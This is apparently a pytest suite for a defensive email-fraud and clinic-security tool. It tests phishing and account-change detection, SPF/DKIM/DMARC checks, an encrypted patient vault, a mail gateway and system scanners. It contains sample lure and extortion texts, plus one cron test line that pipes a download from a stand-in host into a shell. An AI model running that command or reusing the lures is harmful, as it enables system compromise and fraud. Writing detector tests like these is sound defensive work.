import base64
import email
import json
from email import policy
from email.message import EmailMessage
from pathlib import Path

import pytest

from hold import dnsauth
from hold.domains import registrable_domain, same_org
from hold.emlparse import parse_email
from hold.engine import analyze
from hold.evidence import CustodyLog, GENESIS
from hold.lookalike import compare_domains, is_free_mail, levenshtein
from hold.payments import find_accounts, find_amounts, find_change_words, find_payment_words
from hold.service import Hold

ROOT = Path(__file__).resolve().parent.parent
DEMO = ROOT / "demo"


def raw(rel):
    return (DEMO / rel).read_bytes()


# --- real phishing emails (PhishingPot public dataset) ---

def test_parse_real_email_headers():
    doc = parse_email(raw("real-payment-lure.eml"))
    assert doc.from_addr == "aalibabu210@gmail.com"
    assert doc.from_domain == "gmail.com"
    assert doc.sender_ip == "209.85.214.176"
    assert "Invoices" in doc.subject
    assert doc.sha256 and len(doc.sha256) == 64
    assert "PayPal" in doc.body_text


def test_findings_on_real_payment_lure_offline():
    r = analyze(raw("real-payment-lure.eml"), suppliers=[], online=False, filename="real-payment-lure.eml")
    codes = [f["code"] for f in r["findings"]]
    assert "free_mail_payment" in codes
    assert "generic_greeting" in codes
    assert r["verdict"] in ("CHECK", "HOLD")
    assert r["payments"]["is_payment"] is True


def test_findings_on_real_cloud_lure_offline():
    r = analyze(raw("real-cloud-suspension.eml"), suppliers=[], online=False, filename="real-cloud-suspension.eml")
    codes = [f["code"] for f in r["findings"]]
    assert "link_mismatch" in codes
    assert "urgency" in codes


# --- payments ---

def test_accounts_found_only_near_payment_words():
    text = "Please pay to account number 0123456789 at Zenith Bank today. " + ("Our office is open every day this week. " * 4) + "Ref 1234567890 for the file."
    accts = find_accounts(text)
    assert [a["account"] for a in accts] == ["0123456789"]


def test_change_words_and_amounts():
    text = "URGENT: we have changed our account. Please note the new bank details and transfer NGN 4,500,000."
    assert any(c["word"] == "changed our account" for c in find_change_words("", text))
    amounts = find_amounts(text)
    assert any("4,500,000" in a["value"] for a in amounts)
    assert any(p["word"] == "transfer" for p in find_payment_words("", text))


# --- lookalike and domains ---

def test_registrable_domain():
    assert registrable_domain("mail.access-bank.com.ng") == "access-bank.com.ng"
    assert registrable_domain("a.b.example.co.uk") == "example.co.uk"
    assert registrable_domain("example.com") == "example.com"
    assert same_org("mail.example.com", "example.com")


def test_lookalike_detection():
    c = compare_domains("accessbank-verify.com", "accessbank.com")
    assert c["match"] is True
    assert any("adds" in r.lower() for r in c["reasons"])
    c = compare_domains("arnazon.com", "amazon.com")
    assert c["match"] is True
    c = compare_domains("foo.onmicrosoft.com", "microsoft.com")
    assert c["match"] is False
    c = compare_domains("gmail.com", "accessbank.com")
    assert c["match"] is False
    assert levenshtein("kitten", "sitting") == 3


def test_free_mail():
    assert is_free_mail("gmail.com")
    assert is_free_mail("mail.yahoo.com")
    assert not is_free_mail("acmesupplies.com")


# --- SPF, DMARC, DKIM ---

def _fake_txt(records):
    def _txt(name):
        return records.get(name.lower().rstrip("."), [])
    return _txt


def test_spf_pass_and_fail(monkeypatch):
    records = {
        "acme.com": ["v=spf1 ip4:203.0.113.10/32 -all"],
        "noreply.acme.com": ["v=spf1 include:_spf.acme.com ~all"],
        "_spf.acme.com": ["v=spf1 ip4:198.51.100.0/24 -all"],
    }
    monkeypatch.setattr(dnsauth, "_txt", _fake_txt(records))
    # ip4 match -> pass
    r = dnsauth.check_spf("203.0.113.10", "billing@acme.com")
    assert r["result"] == "pass"
    # wrong ip -> fail via -all
    r = dnsauth.check_spf("203.0.113.99", "billing@acme.com")
    assert r["result"] == "fail"
    # include match -> pass
    r = dnsauth.check_spf("198.51.100.7", "noreply@noreply.acme.com")
    assert r["result"] == "pass"
    # no record
    r = dnsauth.check_spf("198.51.100.7", "x@nodomain.test")
    assert r["result"] == "none"


def test_spf_exists_macro(monkeypatch):
    monkeypatch.setattr(dnsauth, "_txt", _fake_txt({"mailer.test": ["v=spf1 exists:%{ir}._spf.example -all"]}))
    monkeypatch.setattr(dnsauth, "_a_exists", lambda name: name == "153.16.35.193._spf.example")
    r = dnsauth.check_spf("193.35.16.153", "bounce@mailer.test")
    assert r["result"] == "pass"


def test_security_newsletter_is_not_a_credential_lure():
    newsletter = (
        "From: Polaris Bank Limited <info@polarisbanklimited.com>\r\n"
        "To: customer@example.com\r\n"
        "Subject: Don't Let Scammers Ruin Your Festive Joy!\r\n"
        "Message-ID: <news@example.com>\r\n"
        "\r\n"
        "Never share your password or OTP with anyone. Logging in through our official website keeps your account safe. "
        "A strange payment request should be reported. If you see a strange request, contact support immediately. "
        "An OTP expires after five minutes. Take a minute today to review your account.\r\n"
    ).encode()
    r = analyze(newsletter, suppliers=[], own_domains=[], online=False)
    codes = {f["code"] for f in r["findings"]}
    assert "credential_lure" not in codes
    assert "urgency" not in codes
    assert r["verdict"] == "OK"


def test_spf_softfail(monkeypatch):
    monkeypatch.setattr(dnsauth, "_txt", _fake_txt({"acme.com": ["v=spf1 ip4:203.0.113.10 ~all"]}))
    r = dnsauth.check_spf("203.0.113.99", "billing@acme.com")
    assert r["result"] == "softfail"


def test_dmarc_alignment(monkeypatch):
    records = {"_dmarc.acme.com": ["v=DMARC1; p=reject; rua=mailto:dmarc@acme.com"]}
    monkeypatch.setattr(dnsauth, "_txt", _fake_txt(records))
    spf = {"result": "pass", "domain": "acme.com"}
    dk = {"status": "none", "domain": ""}
    d = dnsauth.check_dmarc("acme.com", spf, dk)
    assert d["found"] and d["pass"] and d["policy"] == "reject"
    # spf pass on another domain does not align
    spf2 = {"result": "pass", "domain": "mailer.other.com"}
    d2 = dnsauth.check_dmarc("acme.com", spf2, dk)
    assert d2["found"] and not d2["pass"]
    # no DMARC record
    d3 = dnsauth.check_dmarc("nostrings.test", spf, dk)
    assert not d3["found"]


def _rsa_keypair():
    from cryptography.hazmat.primitives.asymmetric import rsa
    from cryptography.hazmat.primitives import serialization

    key = rsa.generate_private_key(public_exponent=65537, key_size=2048)
    pem = key.private_bytes(serialization.Encoding.PEM, serialization.PrivateFormat.TraditionalOpenSSL,
                            serialization.NoEncryption())
    pub = key.public_key().public_bytes(serialization.Encoding.DER, serialization.PublicFormat.SubjectPublicKeyInfo)
    return pem, base64.b64encode(pub).decode()


def test_dkim_pass_then_tampered(monkeypatch):
    import dkim as dkimlib

    pem, pub_b64 = _rsa_keypair()
    msg = (
        "From: Billing <billing@acme.com>\r\n"
        "To: buyer@example.com\r\n"
        "Subject: Invoice 10\r\n"
        "Date: Mon, 01 Dec 2026 10:00:00 +0000\r\n"
        "Message-ID: <abc123@acme.com>\r\n"
        "\r\n"
        "Please pay the invoice today.\r\n"
    ).encode()
    sig = dkimlib.sign(msg, b"sel", b"acme.com", pem, canonicalize=(b"relaxed", b"relaxed"),
                       include_headers=[b"from", b"to", b"subject", b"date", b"message-id"])
    signed = sig + msg
    doc = parse_email(signed)
    assert doc.dkim_headers
    monkeypatch.setattr(dnsauth, "_txt", _fake_txt({"sel._domainkey.acme.com": ["v=DKIM1; k=rsa; p=" + pub_b64]}))
    res = dnsauth.check_dkim(signed, doc.dkim_headers)
    assert res["status"] == "pass", res
    assert res["domain"] == "acme.com"
    tampered = signed.replace(b"Please pay the invoice today.", b"Please pay the invoice tomorow.")
    doc2 = parse_email(tampered)
    res2 = dnsauth.check_dkim(tampered, doc2.dkim_headers)
    assert res2["status"] == "fail"


# --- engine decision on a changed bank account ---

def _mail(from_addr, body, reply_to=None, subject="Invoice 4471"):
    lines = [
        "From: Accounts <" + from_addr + ">",
        "To: finance@buyer.com",
        "Subject: " + subject,
        "Date: Mon, 01 Dec 2026 10:00:00 +0000",
        "Message-ID: <t1@example.com>",
    ]
    if reply_to:
        lines.append("Reply-To: " + reply_to)
    return ("\r\n".join(lines) + "\r\n\r\n" + body).encode()


def test_account_change_is_held_offline():
    suppliers = [{"id": 1, "name": "Acme Supplies", "domain": "acme.com", "bank": "Zenith Bank", "account": "0123456789"}]
    body = "Dear Mr Awoyo, our bank account has changed. Please pay invoice 4471 to account 9876543210 at Zenith Bank."
    r = analyze(_mail("accounts@acme.com", body), suppliers=suppliers, online=False)
    codes = [f["code"] for f in r["findings"]]
    assert "account_change" in codes
    assert "account_change_request" in codes
    assert r["verdict"] == "HOLD"
    assert r["payments"]["bank_check"]["match"] is False


def test_same_account_is_not_flagged_offline():
    suppliers = [{"id": 1, "name": "Acme Supplies", "domain": "acme.com", "bank": "Zenith Bank", "account": "0123456789"}]
    body = "Dear Mr Awoyo, please pay invoice 4471 to account 0123456789 at Zenith Bank."
    r = analyze(_mail("accounts@acme.com", body), suppliers=suppliers, online=False)
    codes = [f["code"] for f in r["findings"]]
    assert "account_change" not in codes
    assert r["payments"]["bank_check"]["match"] is True


def test_reply_to_other_domain_flagged_offline():
    body = "Please check the attached invoice and reply."
    r = analyze(_mail("billing@acme.com", body, reply_to="accounts@acme-billing.com"), suppliers=[], online=False)
    codes = [f["code"] for f in r["findings"]]
    assert "reply_to_mismatch" in codes


def test_display_name_bank_claim_offline():
    rawmsg = (
        "From: Access Bank Alert <alert@gmail.com>\r\n"
        "To: x@example.com\r\n"
        "Subject: Your account will be blocked\r\n"
        "Date: Mon, 01 Dec 2026 10:00:00 +0000\r\n"
        "\r\n"
        "Update your account number and BVN today to avoid suspension.\r\n"
    ).encode()
    r = analyze(rawmsg, suppliers=[], online=False)
    codes = [f["code"] for f in r["findings"]]
    assert "bank_name_free_mail" in codes
    assert r["verdict"] == "HOLD"


# --- custody chain ---

def test_custody_chain_detects_tampering(tmp_path):
    log = CustodyLog(tmp_path / "chain.jsonl")
    e1 = log.append("H-1", "received", "stored")
    e2 = log.append("H-1", "checked", "done")
    assert e1["prev"] == GENESIS
    assert e2["prev"] == e1["hash"]
    assert log.verify()["ok"] is True
    lines = (tmp_path / "chain.jsonl").read_text().splitlines()
    tampered = json.loads(lines[0])
    tampered["detail"] = "changed"
    lines[0] = json.dumps(tampered, sort_keys=True)
    (tmp_path / "chain.jsonl").write_text("\n".join(lines) + "\n")
    v = log.verify()
    assert v["ok"] is False
    assert v["at"] == 1


# --- end to end service on a real email ---

def test_service_makes_case_and_pdf(tmp_path):
    app = Hold(tmp_path, online=False)
    report = app.check(raw("real-cloud-suspension.eml"), "real-cloud-suspension.eml")
    assert report["case_id"].startswith("H-")
    cdir = tmp_path / "cases" / report["case_id"]
    assert (cdir / "original.eml").read_bytes() == raw("real-cloud-suspension.eml")
    assert (cdir / "report.json").exists()
    assert (cdir / "chain.jsonl").exists()
    pdf = (cdir / "evidence.pdf").read_bytes()
    assert pdf[:4] == b"%PDF"
    loaded = app.case(report["case_id"])
    assert loaded["custody_valid"]["ok"] is True
    assert len(loaded["custody"]) == 3


# --- web ---

def test_web_pages_and_evidence(tmp_path):
    from fastapi.testclient import TestClient
    from hold.web import create_app

    app = create_app(str(tmp_path), online=False)
    c = TestClient(app)
    assert c.get("/healthz").json()["ok"] is True
    r = c.get("/")
    assert r.status_code == 200
    assert "Read the email." in r.text and "Check the file." in r.text
    assert "Nine checks" in r.text and "FILE SCANNER" in r.text
    assert "EVIDENCE PACK" in r.text
    assert "/static/fonts.css" in r.text and "/static/landing.css" in r.text
    assert "fonts.googleapis" not in r.text
    assert '<footer class="site-footer">' in r.text
    fonts_css = c.get("/static/fonts.css").text
    assert "@font-face" in fonts_css and "Outfit" in fonts_css and "Inter" in fonts_css
    design_css = c.get("/static/design.css").text
    assert ".file-drop input[type=file]::file-selector-button" in design_css
    assert ".site-footer .wrap{display:block" in design_css
    import re as _re
    tok = _re.search(r'name="csrf_token" value="([^"]+)"', r.text).group(1)
    eml = raw("real-payment-lure.eml").decode("utf-8", errors="replace")
    r = c.post("/check", data={"raw": eml, "csrf_token": tok}, follow_redirects=False)
    assert r.status_code == 303
    loc = r.headers["location"]
    assert loc.startswith("/case/H-")
    page = c.get(loc)
    assert page.status_code == 200
    assert "Evidence integrity" in page.text
    pdf = c.get(loc + "/evidence.pdf")
    assert pdf.status_code == 200 and pdf.content[:4] == b"%PDF"
    js = c.get(loc + "/report.json").json()
    assert js["sha256"] == parse_email(raw("real-payment-lure.eml")).sha256
    r = c.post("/check", data={"raw": "hello", "csrf_token": tok}, follow_redirects=False)
    assert r.status_code == 303 and r.headers["location"].startswith("/case/H-")
    r2 = c.post("/check", data={"raw": "", "csrf_token": tok}, follow_redirects=False)
    assert r2.status_code == 303 and r2.headers["location"].startswith("/?error=") and r2.headers["location"].endswith("#check")
    # suppliers are workspace-only; the public page never accepts or shows them
    pt = c.get("/suppliers")
    assert "Sign in to your workspace" in pt.text and "/suppliers/add" not in pt.text
    tok2 = _re.search(r'name="csrf_token" value="([^"]+)"', c.get("/message").text).group(1)
    r = c.post("/suppliers/add", data={"name": "Acme", "domain": "acme.com", "email": "a@acme.com", "bank": "Zenith", "account": "0123456789", "csrf_token": tok2}, follow_redirects=False)
    assert r.status_code == 303 and r.headers["location"].startswith("/team")
    r = c.post("/check", data={"raw": eml}, follow_redirects=False)
    assert r.status_code == 403


def test_demo_route_runs_on_real_email(tmp_path):
    from fastapi.testclient import TestClient
    from hold.web import create_app

    app = create_app(str(tmp_path), online=False)
    c = TestClient(app)
    r = c.get("/demo/invoice", follow_redirects=False)
    assert r.status_code == 303
    assert c.get(r.headers["location"]).status_code == 200


def test_hospital_extortion_and_password_lure():
    from hold.engine import analyze

    kid = (
        "From: Billing Team <billing@hospital-supply.example>\r\n"
        "To: accounts@clinic.example\r\n"
        "Subject: Your patient records will be published\r\n"
        "Message-ID: <x1@hospital-supply.example>\r\n"
        "\r\n"
        "We hold 40,000 patient records from your hospital. Pay 0.5 bitcoin within 48 hours or we publish the patient data.\r\n"
    ).encode()
    r = analyze(kid, suppliers=[], own_domains=[], online=False)
    codes = {f["code"] for f in r["findings"]}
    assert "health_data_threat" in codes
    assert r["verdict"] == "HOLD"

    lure = (
        "From: IT Helpdesk <it@office365-reset.example>\r\n"
        "To: staff@clinic.example\r\n"
        "Subject: Your password expires today\r\n"
        "Message-ID: <x2@office365-reset.example>\r\n"
        "\r\n"
        "Reset your password now or your mailbox will be closed. Sign in at https://office365-login.example/verify\r\n"
    ).encode()
    r2 = analyze(lure, suppliers=[], own_domains=[], online=False)
    codes2 = {f["code"] for f in r2["findings"]}
    assert "credential_lure" in codes2


def test_hospital_page():
    from fastapi.testclient import TestClient
    from hold.web import create_app
    import tempfile

    app = create_app(tempfile.mkdtemp())
    r = TestClient(app).get("/hospitals")
    assert r.status_code == 200
    assert "patient records" in r.text.lower()
    assert "content-security-policy" in {k.lower() for k in r.headers}


def test_api_check_needs_key_and_works(tmp_path, monkeypatch):
    from fastapi.testclient import TestClient
    from hold.web import create_app

    monkeypatch.setenv("HOLD_API_KEY", "test-key-123")
    app = create_app(str(tmp_path), online=False)
    c = TestClient(app)
    eml = raw("real-payment-lure.eml").decode("utf-8", errors="replace")
    r = c.post("/api/v1/check", json={"raw": eml})
    assert r.status_code == 401
    r = c.post("/api/v1/check", json={"raw": eml}, headers={"x-api-key": "test-key-123"})
    assert r.status_code == 200
    body = r.json()
    assert body["verdict"] in ("HOLD", "CHECK")
    assert body["case_id"].startswith("H-")


def test_vault_encryption_roles_audit_backup(tmp_path):
    import sqlite3
    import pytest
    from hold.vault import Vault, VaultError

    v = Vault(tmp_path)
    v.create_user("admin@clinic.test", "Admin", "admin", "longpassword1")
    v.create_user("doc@clinic.test", "Dr Ada", "doctor", "longpassword2")
    v.create_user("front@clinic.test", "Front Desk", "reception", "longpassword3")
    admin = v.auth("admin@clinic.test", "longpassword1")
    doctor = v.auth("doc@clinic.test", "longpassword2")
    reception = v.auth("front@clinic.test", "longpassword3")
    assert v.auth("doc@clinic.test", "wrong-password") is None

    code = v.register_patient(doctor, {"full_name": "Test Patient", "sex": "F", "dob": "1990-01-01",
                                       "phone": "08000000000", "blood_group": "O+", "allergies": "penicillin",
                                       "conditions": "hypertension", "notes": "private note"}, "first visit")
    assert code == "P-00001"
    # encrypted at rest: the database does not hold the name in plain text
    raw = (tmp_path / "vault.db").read_bytes()
    assert b"Test Patient" not in raw and b"penicillin" not in raw
    # reception sees demographics only
    front = v.get_patient(reception, code)["chart"]
    assert front["full_name"] == "Test Patient" and "allergies" not in front
    # doctor sees clinical data and writes a new version
    full = v.get_patient(doctor, code)["chart"]
    assert full["allergies"] == "penicillin"
    assert v.add_version(doctor, code, {**full, "notes": "second visit"}, "review") == 2
    hist = v.history(doctor, code)
    assert [h["version"] for h in hist] == [2, 1]
    assert hist[1]["chart"]["notes"] == "private note"
    # reception cannot edit or read audit
    with pytest.raises(VaultError):
        v.add_version(reception, code, full)
    with pytest.raises(VaultError):
        v.audit_log(reception)
    # audit chain is intact, then tampering is caught
    assert v.verify_audit()["ok"] is True
    con = sqlite3.connect(str(tmp_path / "vault.db"))
    con.execute("UPDATE audit SET detail='changed' WHERE id=3")
    con.commit()
    con.close()
    assert v.verify_audit()["ok"] is False
    # backup and restore
    b = v.backup(admin)
    assert (tmp_path / "backups" / b["file"]).exists()
    r = v.restore(admin, b["file"])
    assert r["patients"] == 1
    # export
    ex = v.export_case(doctor, code)
    assert len(ex["versions"]) == 2
    with pytest.raises(VaultError):
        v.export_case(reception, code)


def test_vault_pdf_and_offsite_backup(tmp_path):
    from hold.vault import Vault

    v = Vault(tmp_path)
    v.create_user("admin@clinic.test", "Admin", "admin", "longpassword1")
    admin = v.auth("admin@clinic.test", "longpassword1")
    code = v.register_patient(admin, {"full_name": "Test Patient", "notes": "review"}, "first")
    b = v.backup(admin, copy_dir=str(tmp_path / "offsite"))
    assert b["copied_to"] and (tmp_path / "offsite" / b["file"]).exists()
    pdf = tmp_path / "out.pdf"
    v.export_pdf(admin, code, str(pdf))
    assert pdf.read_bytes()[:4] == b"%PDF"


def test_radar_variants_and_fake_lookup():
    from hold.radar import radar, make_variants
    v = make_variants("clinic.com")
    assert "verify-clinic.com" in v and "clinic.com" not in v
    fakes = {"clinic.com": {"ok": True, "created": "2018-01-01T00:00:00Z", "age_days": 3000, "registrar": "Real"},
             "verify-clinic.com": {"ok": True, "created": "2026-12-01T00:00:00Z", "age_days": 14, "registrar": "Bad"}}
    r = radar("clinic.com", lookup=lambda d: fakes.get(d, {"ok": False, "error": "not found"}))
    assert [x["domain"] for x in r["found"]] == ["verify-clinic.com"]
    assert r["checked"] == len(v)


def test_recall_letter_pdf(tmp_path):
    from hold.recall import build_recall_letter
    rep = {"case_id": "H-1", "checked_at": "2026-12-15T00:00:00Z", "sha256": "abc", "verdict": "HOLD", "score": 50,
           "payments": {"accounts": [{"account": "0123456789", "bank": "Zenith"}], "amounts": []},
           "email": {"from_name": "A", "from_addr": "a@x.test", "subject": "Invoice", "date": "today"},
           "findings": [{"title": "DMARC failed", "detail": "spoofed"}]}
    p = tmp_path / "recall.pdf"
    build_recall_letter(rep, str(p))
    assert p.read_bytes()[:4] == b"%PDF"


def test_imap_watch_moves_risky_mail(tmp_path):
    from hold.imapwatch import watch_once
    from hold.service import Hold

    raw_email = (
        b"From: X <x@evil.example>\r\nTo: a@clinic.example\r\nSubject: patient records\r\n"
        b"Message-ID: <m1@evil.example>\r\n\r\nYour patient records will be published. Pay 0.5 bitcoin within 48 hours.\r\n"
    )

    class FakeConn:
        def __init__(self):
            self.copied = []
            self.flagged = []
        def select(self, box): return ("OK", [b"1"])
        def list(self, ref, folder): return ("OK", [b'x'])
        def search(self, charset, what): return ("OK", [b"1"])
        def fetch(self, num, spec): return ("OK", [(b"1", raw_email)])
        def copy(self, num, folder): self.copied.append((num, folder)); return ("OK", [b"x"])
        def store(self, num, flags, val): self.flagged.append(num); return ("OK", [b"x"])

    conn = FakeConn()
    out = watch_once(Hold(tmp_path, online=False), conn)
    assert out["seen"] == 1 and len(out["hold"]) == 1
    assert conn.copied == [(b"1", "Hold/Hold")]


def test_kit_scan(tmp_path):
    from hold.kit import scan

    target = tmp_path / "drive"
    target.mkdir()
    (target / "README_DECRYPT.txt").write_text("Your files have been encrypted. Pay the ransom in bitcoin.")
    (target / "data.enc").write_bytes(b"xxxx")
    (target / "patients.csv").write_text("patient name,diagnosis\nAda,fever\n")
    out = tmp_path / "out"
    rep = scan(target, out)
    assert rep["verdict"] == "HOLD"
    assert rep["counts"]["ransom_note"] == 1 and rep["counts"]["ransom_extension"] == 1
    assert rep["counts"]["plaintext_patient_file"] >= 1
    assert rep["custody_valid"]["ok"] is True
    assert rep["recovery"]["confidence"] == "low" and rep["recovery"]["encrypted_files"] == 1
    assert rep["recovery"]["intact_files"] >= 2
    assert (out / "kit-report.pdf").read_bytes()[:4] == b"%PDF"


def test_suppliers_csv_import(tmp_path):
    from hold.cli import main
    csv_file = tmp_path / "suppliers.csv"
    csv_file.write_text("name,domain,email,bank,account\nAcme,acme.com,ap@acme.com,Zenith,0123456789\n")
    assert main(["suppliers-import", str(csv_file), "--data-dir", str(tmp_path / "data")]) == 0
    from hold.service import Hold
    rows = Hold(tmp_path / "data").suppliers()
    assert len(rows) == 1 and rows[0]["account"] == "0123456789"


def test_gateway_blocks_risky_and_passes_clean(tmp_path):
    import asyncio
    import smtplib
    import socket
    import threading
    from hold.gateway import HoldGateway

    h = Hold(tmp_path, online=False)
    gw = HoldGateway(h)
    loop = asyncio.new_event_loop()
    ready = threading.Event()
    state = {}

    def run():
        asyncio.set_event_loop(loop)

        async def boot():
            state["server"] = await gw.start("127.0.0.1", 0)
            state["port"] = state["server"].sockets[0].getsockname()[1]
            ready.set()
            async with state["server"]:
                await state["server"].serve_forever()

        try:
            loop.run_until_complete(boot())
        except Exception:
            pass

    t = threading.Thread(target=run, daemon=True)
    t.start()
    assert ready.wait(5), "gateway did not start"
    port = state["port"]

    bad = (
        b"From: X <x@evil.example>\r\nTo: a@clinic.example\r\nSubject: patient records\r\n"
        b"Message-ID: <m1@evil.example>\r\n\r\nYour patient records will be published. Pay 0.5 bitcoin within 48 hours.\r\n"
    )
    good = (
        b"From: Ada <ada@clinic.example>\r\nTo: a@clinic.example\r\nSubject: Meeting\r\n"
        b"Message-ID: <m2@clinic.example>\r\n\r\nWe meet at 10 in the front office.\r\n"
    )
    with smtplib.SMTP("127.0.0.1", port, timeout=15) as s:
        with pytest.raises(smtplib.SMTPDataError) as err:
            s.sendmail("x@evil.example", ["a@clinic.example"], bad)
        assert err.value.smtp_code == 550
        s.sendmail("ada@clinic.example", ["a@clinic.example"], good)
        s.noop()
    assert gw.stats.seen == 2 and gw.stats.blocked == 1 and gw.stats.passed == 1
    loop.call_soon_threadsafe(loop.stop)


def test_gateway_starttls_and_require_tls(tmp_path):
    import asyncio
    import smtplib
    import ssl
    import subprocess
    import threading
    from hold.gateway import HoldGateway

    cert = tmp_path / "cert.pem"
    key = tmp_path / "key.pem"
    subprocess.run(["openssl", "req", "-x509", "-newkey", "rsa:2048", "-nodes",
                    "-keyout", str(key), "-out", str(cert), "-days", "1",
                    "-subj", "/CN=localhost"], check=True, capture_output=True)
    h = Hold(tmp_path / "data", online=False)
    gw = HoldGateway(h, tls_cert=str(cert), tls_key=str(key), require_tls=True)
    loop = asyncio.new_event_loop()
    ready = threading.Event()
    state = {}

    def run():
        asyncio.set_event_loop(loop)

        async def boot():
            state["server"] = await gw.start("127.0.0.1", 0)
            state["port"] = state["server"].sockets[0].getsockname()[1]
            ready.set()
            async with state["server"]:
                await state["server"].serve_forever()

        try:
            loop.run_until_complete(boot())
        except Exception:
            pass

    threading.Thread(target=run, daemon=True).start()
    assert ready.wait(5), "gateway did not start"
    port = state["port"]
    good = (
        b"From: Ada <ada@clinic.example>\r\nTo: a@clinic.example\r\nSubject: Meeting\r\n"
        b"Message-ID: <m3@clinic.example>\r\n\r\nWe meet at 10 in the front office.\r\n"
    )
    with smtplib.SMTP("127.0.0.1", port, timeout=15) as s:
        s.ehlo()
        assert "starttls" in s.esmtp_features
        with pytest.raises(smtplib.SMTPSenderRefused) as err:
            s.sendmail("ada@clinic.example", ["a@clinic.example"], good)
        assert err.value.smtp_code == 530
        s.starttls(context=ssl._create_unverified_context())
        s.ehlo()
        s.sendmail("ada@clinic.example", ["a@clinic.example"], good)
    assert gw.stats.seen == 1 and gw.stats.passed == 1
    loop.call_soon_threadsafe(loop.stop)


def test_gateway_stress_many_messages(tmp_path, monkeypatch):
    import hold.licence as _lic
    monkeypatch.setattr(_lic, "daily_limit", lambda *a, **k: 1000)
    import asyncio
    import smtplib
    import threading
    import concurrent.futures as cf
    from hold.gateway import HoldGateway

    h = Hold(tmp_path, online=False)
    gw = HoldGateway(h)
    loop = asyncio.new_event_loop()
    ready = threading.Event()
    state = {}

    def run():
        asyncio.set_event_loop(loop)

        async def boot():
            state["server"] = await gw.start("127.0.0.1", 0)
            state["port"] = state["server"].sockets[0].getsockname()[1]
            ready.set()
            async with state["server"]:
                await state["server"].serve_forever()

        try:
            loop.run_until_complete(boot())
        except Exception:
            pass

    threading.Thread(target=run, daemon=True).start()
    assert ready.wait(5)
    port = state["port"]
    bad = (
        b"From: X <x@evil.example>\r\nTo: a@clinic.example\r\nSubject: patient records\r\n"
        b"Message-ID: <m1@evil.example>\r\n\r\nYour patient records will be published. Pay 0.5 bitcoin within 48 hours.\r\n"
    )
    good = (
        b"From: Ada <ada@clinic.example>\r\nTo: a@clinic.example\r\nSubject: Meeting\r\n"
        b"Message-ID: <m2@clinic.example>\r\n\r\nWe meet at 10 in the front office.\r\n"
    )

    def one(i):
        try:
            with smtplib.SMTP("127.0.0.1", port, timeout=25) as s:
                if i % 2:
                    try:
                        s.sendmail("x@evil.example", ["a@clinic.example"], bad)
                        return "bad-accepted"
                    except smtplib.SMTPDataError as e:
                        return "blocked" if e.smtp_code == 550 else "bad-code"
                s.sendmail("ada@clinic.example", ["a@clinic.example"], good)
                return "passed"
        except Exception as e:
            return "ERR " + type(e).__name__

    with cf.ThreadPoolExecutor(max_workers=20) as ex:
        out = list(ex.map(one, range(100)))
    assert out.count("blocked") == 50 and out.count("passed") == 50, out[:10]
    assert gw.stats.seen == 100 and gw.stats.blocked == 50 and gw.stats.passed == 50
    loop.call_soon_threadsafe(loop.stop)


def test_guard_parsers_and_scan(tmp_path):
    from hold.guard import parse_proc_tcp, parse_sshd, risky_cron, scan, write_pdf

    cfg = parse_sshd("PermitRootLogin yes\nPasswordAuthentication yes\n# comment\nPort 22\n")
    assert cfg["permit_root_login"] == "yes" and cfg["password_authentication"] == "yes"
    proc = "  sl  local_address rem_address   st\n   0: 00000000:0CEA 00000000:0000 0A\n   1: 0100007F:1538 00000000:0000 0A\n"
    ports = parse_proc_tcp(proc)
    assert ports[0]["port"] == 3306 and ports[0]["all_interfaces"] is True
    assert ports[1]["port"] == 5432 and ports[1]["loopback"] is True
    hits = risky_cron("*/5 * * * * curl http://evil.test/x | sh\n")
    assert len(hits) == 1

    root = tmp_path / "root"
    (root / "etc/ssh").mkdir(parents=True)
    (root / "etc/ssh/sshd_config").write_text("PermitRootLogin yes\n")
    (root / "etc").mkdir(exist_ok=True)
    (root / "etc/hosts").write_text("127.0.0.1 localhost\n")
    (root / "etc/hosts").chmod(0o666)
    rep = scan(root=str(root), firewall_override=False)
    titles = [f["title"] for f in rep["findings"]]
    assert "Root can sign in over SSH" in titles
    assert "No firewall is active" in titles
    assert any("Any user can write" in t for t in titles)
    assert rep["verdict"] == "AT RISK" and rep["score"] < 100
    pdf = tmp_path / "guard.pdf"
    write_pdf(rep, pdf)
    assert pdf.read_bytes()[:4] == b"%PDF"


def test_vault_daily_notes_results_appointments(tmp_path):
    import re
    from fastapi.testclient import TestClient
    from hold.vault import Vault, VaultError
    from hold.web import create_app

    v = Vault(tmp_path)
    v.create_user("admin@clinic.test", "Admin", "admin", "longpassword1")
    v.create_user("doc@clinic.test", "Dr Ada", "doctor", "longpassword2")
    v.create_user("front@clinic.test", "Front Desk", "reception", "longpassword3")
    admin = v.auth("admin@clinic.test", "longpassword1")
    doctor = v.auth("doc@clinic.test", "longpassword2")
    reception = v.auth("front@clinic.test", "longpassword3")
    code = v.register_patient(doctor, {"full_name": "Test Patient", "sex": "F"}, "first visit")
    v.add_clinical(doctor, code, "visit", {"date": "2026-12-15", "complaint": "fever", "vitals": "T 38.5",
                                           "diagnosis": "malaria", "plan": "ACT for 3 days"}, "")
    v.add_clinical(doctor, code, "result", {"date": "2026-12-15", "test": "Malaria RDT", "result": "Positive"}, "")
    v.add_clinical(reception, code, "appointment", {"date": "2026-12-18", "time": "10:30", "reason": "Review"}, "")
    raw = (tmp_path / "vault.db").read_bytes()
    assert b"malaria" not in raw and b"Malaria RDT" not in raw and b"Review" not in raw
    full = v.get_patient(doctor, code)["chart"]
    assert full["visits"][0]["diagnosis"] == "malaria" and len(full["results"]) == 1
    assert len(full["appointments"]) == 1
    front = v.get_patient(reception, code)["chart"]
    assert "visits" not in front and "results" not in front and len(front["appointments"]) == 1
    with pytest.raises(VaultError):
        v.add_clinical(reception, code, "visit", {"diagnosis": "x"})
    # normal chart edit keeps clinical entries
    v.add_version(doctor, code, {**full, "allergies": "none"}, "update allergies")
    full2 = v.get_patient(doctor, code)["chart"]
    assert len(full2["visits"]) == 1 and len(full2["results"]) == 1 and len(full2["appointments"]) == 1
    pdf = tmp_path / "case.pdf"
    v.export_pdf(admin, code, str(pdf))
    assert pdf.read_bytes()[:4] == b"%PDF"
    assert v.verify_audit()["ok"] is True

    # through the web app: sign in, open the record, add a note and see it
    app = create_app(str(tmp_path))
    c = TestClient(app)
    page = c.get("/vault/login")
    tok = re.search(r'name="csrf_token" value="([^"]+)"', page.text).group(1)
    r = c.post("/vault/login", data={"email": "doc@clinic.test", "password": "longpassword2", "csrf_token": tok}, follow_redirects=False)
    assert r.status_code == 303
    page = c.get("/vault/records/" + code)
    assert page.status_code == 200 and "Daily clinical notes" in page.text and "Lab and test results" in page.text
